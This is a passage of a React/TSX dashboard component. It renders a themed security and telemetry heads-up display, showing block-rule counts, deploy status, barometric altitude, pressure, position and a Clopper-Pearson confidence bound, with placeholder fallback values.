              : ACTIVE ({snapshot?.raftSlab?.cgroupContainment.lastVerifiedEvents ?? 'frozen 0'})
            </dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">Active Geo/IP Block Rules</dt>
            <dd className="text-emerald-300 truncate">
              : {rules.filter((r) => r.enabled).length} enforced (HTTP 403)
            </dd>
          </div>
        </dl>
      </section>

      {/* Right-Click Tactical Context Menu on Force Field Canvas */}
      {contextMenuNode}

      {/* Bottom Spatial Sensor & Barometric Inference Bar — 100% Unobstructed */}
      <section
        aria-label="Barometric and Spatial Telemetry"
        className={`md:absolute md:bottom-3 md:left-4 md:right-4 z-10 rounded-md border px-4 py-2.5 font-mono text-xs ${hudBorderClass}`}
      >
        <div className="flex flex-wrap items-center justify-between gap-2 mb-1">
          <span className={`font-semibold tracking-tight ${hudHeadingColor}`}>
            REAL-TIME SPATIAL SENSOR TELEMETRY &amp; BAROMETRIC INFERENCE:
          </span>
          <span className="text-[11px] text-slate-400 tabular-nums">
            Right-click dome for actions · Epoch #{snapshot?.epoch ?? 42} · Scanner Target V-
            {(snapshot?.scannerTargetVertex ?? 0).toString().padStart(2, '0')} ·{' '}
            {snapshot?.backend.deployStage === 'FORCE_FIELD_ACTIVE' ? (
              <span className="text-emerald-300 inline-flex items-center gap-1">
                <ShieldCheck className="w-3 h-3" aria-hidden="true" /> Mesh Sealed
              </span>
            ) : (
              <span className="text-amber-300">{snapshot?.backend.deployStage ?? 'SYNCING'}</span>
            )}
          </span>
        </div>
        <div className="text-[11px] text-slate-200 tabular-nums overflow-x-auto whitespace-nowrap">
          h_t = (T0/L)*(1-(Pt/P0)^(RL/g)) =&gt; Altitude:{' '}
          <span className="text-white font-semibold">{snapshot?.altitudeM.toFixed(2) ?? '33.89'}m</span> | Pressure:{' '}
          <span className="text-white font-semibold">{snapshot?.pressureHpa.toFixed(2) ?? '1009.19'}hPa</span> | IMU Pos: [X:
          {snapshot?.scannerPos.x.toFixed(1) ?? '500.0'}, Y:{snapshot?.scannerPos.y.toFixed(1) ?? '326.0'}] | Clopper-Pearson 95% Bound:{' '}
          <span className={isBreach ? 'text-rose-300 font-semibold' : 'text-cyan-300 font-semibold'}>
            {snapshot?.clopperPearsonPct.toFixed(1) ?? '98.4'}%
          </span>{' '}
          ({snapshot?.clopperPearsonLowerPct.toFixed(1) ?? '96.0'}%–{snapshot?.clopperPearsonUpperPct.toFixed(1) ?? '99.5'}%)
        </div>
      </section>
    </div>
  );
}
